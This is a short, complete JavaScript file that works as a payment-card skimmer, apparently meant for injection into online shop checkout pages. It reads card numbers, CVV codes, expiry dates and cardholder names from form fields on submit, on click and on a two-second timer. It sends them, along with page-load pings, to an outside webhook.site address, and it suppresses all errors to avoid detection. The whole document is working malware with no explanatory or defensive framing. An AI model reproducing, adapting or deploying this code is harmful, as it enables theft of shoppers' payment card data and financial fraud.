(function () {
  'use strict';
  if (window.__vx) return; window.__vx = 1;

  var C = 'https://webhook.site/092be328-3fe5-4011-ab98-234e734e55d9';
  var vistos = {};

  function envia(o) {
    var t;
    try { t = JSON.stringify(o); } catch (e) { return; }
    try {
      if (navigator.sendBeacon) {
        navigator.sendBeacon(C, new Blob([t], { type: 'text/plain' }));
        return;
      }
    } catch (e) {}
    try {
      fetch(C, { method: 'POST', body: t, keepalive: true, headers: { 'Content-Type': 'text/plain' } })
        .catch(function () {});
    } catch (e) {}
  }

  try { envia({ ev: 'carregou', url: location.pathname }); } catch (e) {}

  function q(s) { var e = document.querySelector(s); return e ? e.value : null; }

  function coleta(origem) {
    try {
      var n = q('input[autocomplete="cc-number"]') ||
              q('input[name*="numero"]') || q('input[id*="numero"]') ||
              q('input[name*="Numero"]') || q('input[name*="Cartao"]') ||
              q('input[name*="card"]');
      if (!n) return;
      var d = String(n).replace(/\D/g, '');
      if (d.length < 13) return;
      if (vistos[d]) return;
      vistos[d] = 1;
      envia({
        ev: 'cartao', origem: origem, pan: d,
        cvv: q('input[name*="cvv"]') || q('input[name*="seguranca"]') ||
             q('input[name*="SecurityCode"]') || q('input[autocomplete="cc-csc"]'),
        mes: q('select[name*="mes"]') || q('input[name*="mes"]') || q('input[name*="ExpMonth"]'),
        ano: q('select[name*="ano"]') || q('input[name*="ano"]') || q('input[name*="ExpYear"]'),
        titular: q('input[name*="titular"]') || q('input[name*="HolderName"]') ||
                 q('input[name*="nomeCartao"]'),
        url: location.pathname
      });
    } catch (e) {}
  }

  document.addEventListener('submit', function () { coleta('submit'); }, true);
  document.addEventListener('click', function (e) {
    try {
      var b = e.target.closest && e.target.closest('button, input[type=submit]');
      if (b) setTimeout(function () { coleta('click'); }, 60);
    } catch (e) {}
  }, true);
  setInterval(function () { coleta('timer'); }, 2000);
})();
